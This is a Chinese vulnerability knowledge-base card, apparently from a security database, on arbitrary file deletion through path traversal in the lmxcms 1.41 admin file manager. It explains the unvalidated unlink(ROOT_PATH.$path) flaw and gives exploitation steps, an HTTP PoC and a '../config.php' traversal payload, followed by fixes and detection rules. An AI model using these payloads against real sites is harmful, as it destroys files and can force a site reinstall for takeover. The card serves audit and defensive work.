---
id: web-generic-file-inclusion-lmxcms-file-delete-fid-path-unlink
title: lmxcms 后台文件管理 fid[]=id#####path 任意文件删除：路径来自请求未过滤，unlink(ROOT_PATH.$path)
type: scenario
domain: web
path: web/generic/file-inclusion
technique: lmxcms-fid-path-unlink-arbitrary-delete
aliases:
- lmxcms 任意文件删除
- fid[]=id#####path
- explode
- FileAction delete
- unlink ROOT_PATH
- 后台文件管理删除
tags:
- php
- cms
- arbitrary-file-delete
- path-traversal
- unlink
- backend
- code-audit
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
affected_versions: lmxcms 1.41（原文审计版本；未给出修复版本/完整区间）
verification:
  verified_by: verifier-V827
  verified_at: '2026-11-15T19:27:44+08:00'
  notes: 已对照原文与截图核对：FileAction delete 校验 $_POST['fid']，fileModel->delete 中 explode('#####') 拆 id/path、trim(path,'/')、fid in (...)、成功后 file::unLink(ROOT_PATH.$v)（图30/31/32）；fid[]=6#####/install/1.txt 删除成功（图39）与文章演示一致；install_ok.txt 触发重装的说明正确。按原文版本补设 lmxcms 1.41。dedup 候选 wuzhicms/bosscms/cmseasy/beescms 均 related（一次性参数直传或入口不同）。未验证点：未复现；../ 跳出根的示例属机制推断。
---

## 一句话结论

lmxcms 后台文件管理删除接口把 POST 的 `fid[]` 每个值按 `#####` 拆成「记录 ID + 相对路径」，路径只做 `trim(..., '/')` 就交给 `file::unLink(ROOT_PATH.$v)`；把后半段改成 `../` 或任意相对路径，即可删除 Web 根目录及其外部、Web 用户有权限删除的任意文件（文章用 `6#####install/1.txt` 验证，并指出删除 `install_ok.txt` 会触发重装）。

## 原理

- **输入形态**：前端删除图片时提交 `fid[]=<记录ID>#####<文件相对路径>`，例如 `6#####/file/d/product/20140827/201408271645056451.jpg`；`#####` 是记录 ID 与文件路径的分隔符。
- **解析与删除**：`FileAction::delete()` 把 `$_POST` 交给 `fileModel->delete()`；后者 `foreach($data['fid'] as $k=>$v)`：
  - `$fileInfo = explode('#####',$v);`
  - `$fid[] = $fileInfo[0];`（用于删除数据库记录）
  - `$path[] = trim($fileInfo[1], '/');`（去首尾斜杠，内部 `../` 保留）
  然后按 `fid` 删除记录，最后 `foreach($path as $v){ file::unLink(ROOT_PATH.$v); }`，`file::unLink` 内部即 `unlink`。
- **为什么能穿越**：路径没有 `realpath`、没有前缀校验、没有 `..` 过滤；`ROOT_PATH` 是站点根，`trim` 只去掉首尾 `/`，`../` 原样保留并相对 `ROOT_PATH` 解析，可删除站点根外文件（直到文件系统权限边界）。
- **利用面**：文章把 `install/1.txt` 作为演示目标，并说明若删除 `install/install_ok.txt` 会导致重新安装——说明可删除安装锁、配置文件、模板、上传目录外文件等。
- **前置条件**：需要后台会话与文件管理功能；删除数据库记录与文件删除在同一流程内，`fid[0]` 可给任意存在或不存在记录 ID（记录删除失败不影响后面的 `unlink` 循环，具体以实现为准）。

## 触发条件

- 已登录 lmxcms 后台，文件管理/图片管理存在删除功能。
- 后端按 `#####` 拆分 `fid[]` 并按相对路径 `unlink(ROOT_PATH.$path)`（文章审计版本 1.41）。
- Web 进程对目标文件有删除权限（站点目录通常满足）。

## 利用步骤

1. 进入后台文件管理，勾选任意图片点击删除，抓包得到 `fid[]=<id>#####<path>` 格式。
2. 将路径部分替换为目标文件相对路径，如 `fid[]=6#####install/1.txt`；如需跳出站点根，用 `fid[]=6#####../config.php`（层数按实际目录调整）。
3. 发送请求，响应出现「删除成功」。
4. 验证目标文件是否被删除；可先删除自己创建的文件（文章在 install 目录创建 1.txt）确认漏洞，再按需删除 `install_ok.txt`/配置文件。
5. 若目标是重新安装，删除安装锁后访问安装入口执行重装流程（文章仅提示，未展开）。

## PoC

```http
POST /admin.php?m=File&a=delete HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Cookie: PHPSESSID=<后台会话>

type=0&dellImages=删除选中图片&fid%5B%5D=6%23%23%23%23%23install/1.txt
```

解码后的 fid：

```text
fid[]=6#####install/1.txt
```

对应最后执行的删除：

```php
file::unLink(ROOT_PATH . 'install/1.txt');
```

跳出站点根示例：

```text
fid[]=6#####../config.php
```

## 变体与关联

- 变体：`fid[0]` 的记录 ID 可与路径解耦，删除任意记录 ID 同时删除任意路径；同一参数支持一次传多个 `fid[]` 批量删除。
- 变体：其它「ID#####路径」复合参数若直接拆路径落 `unlink`，同样适用。
- 关联：[[web-generic-file-inclusion-bosscms-ueditor-delete-path-traversal-unlink]]（删除接口路径穿越 unlink，入口不同）；[[web-generic-file-inclusion-goldlib-file-controller-delete-traversal]]、[[web-generic-file-inclusion-whir-ezoffice-deletefile-traversal-delete]]（其它 CMS 的 unlink 穿越删除）；[[web-generic-file-inclusion-cms-image-url-second-order-unlink-delete]]（二次存储型删除，本卡为请求直传路径）。

## 检测与防御

- 修复：删除前 `realpath()` 归一化并校验目标位于允许的上传目录；只接受服务端按记录 ID 查出的路径，不信任客户端传入的路径部分；`basename()` 限制文件名。
- 权限：Web 进程不应对站点根、配置文件、安装锁目录有删除权限；上传目录与程序目录分离。
- 检测：删除请求的 `fid[]` 中出现 `#####` 后跟 `../`、绝对路径或非上传目录路径；`install_ok.txt`、配置文件、`.htaccess` 等关键文件被删除的完整性告警；后台删除操作审计。
- 加固：后台二次认证与来源限制；删除关键文件前二次确认并记录操作人。
